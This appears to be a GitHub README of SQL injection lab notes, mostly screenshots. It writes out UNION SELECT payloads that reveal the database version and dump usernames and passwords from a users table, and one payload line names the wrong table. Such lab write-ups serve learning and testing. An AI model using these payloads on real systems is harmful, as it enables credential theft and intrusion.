![image](https://github.com/archie-archana/Web-Application-Sedcurity/assets/140914702/9f93bf1b-3dac-4364-8724-3ecba642dd93)
# SQL injection attack, querying the database type and version on MySQL and Microsoft

payload to display the database version:

'+UNION+SELECT+@@version,+NULL#

![Screenshot 2024-04-24 205428](https://github.com/archie-archana/Web-Application-Sedcurity/assets/140914702/c87e2c9b-e3f8-4456-a135-5c0e50f0c818)


![Screenshot 2024-04-24 205418](https://github.com/archie-archana/Web-Application-Sedcurity/assets/140914702/4a8344ef-2016-46a9-8504-2cab3b1d0777)

![Screenshot 2024-04-24 205358](https://github.com/archie-archana/Web-Application-Sedcurity/assets/140914702/07d380a2-3e97-4c0a-8dd4-2ae9a18808d6)




***

***
![image](https://github.com/archie-archana/Web-Application-Sedcurity/assets/140914702/6e1329c0-ab04-4b5e-87be-2165ab54f08a)

# SQL injection attack, listing the database contents on non-Oracle databases
PRACTITIONER
Determining number of columns that the vulnerable query is using by order by

![image](https://github.com/archie-archana/Web-Application-Sedcurity/assets/140914702/1d434425-894c-4422-8dc4-5497db870d2d)

![image](https://github.com/archie-archana/Web-Application-Sedcurity/assets/140914702/e5ca0637-9116-4be7-925a-959d2d6c22ca)

determining database version

![image](https://github.com/archie-archana/Web-Application-Sedcurity/assets/140914702/c673da9b-336d-42db-a369-26b9cd846c30)

table containing user information

![image](https://github.com/archie-archana/Web-Application-Sedcurity/assets/140914702/d1f33120-e6cd-4b56-b594-1ae9ae2bf2eb)

Find the names of the columns containing usernames and passwords

![image](https://github.com/archie-archana/Web-Application-Sedcurity/assets/140914702/fa8c417b-ff4c-4598-8604-bedf0292cd9d)

Use the following payload (replacing the table and column names) to retrieve the usernames and passwords for all users:

username_yqxxvc  password_bhzplf
'+UNION+SELECT+username_yqxxvc,+password_bhzplf+FROM+username_yqxxvc--
Accessories'+UNION+SELECT+username_yqxxvc,+password_bhzplf+FROM+users_wvmxao--

![image](https://github.com/archie-archana/Web-Application-Sedcurity/assets/140914702/57fd7a91-770f-4957-8da9-583c7e277f2b)







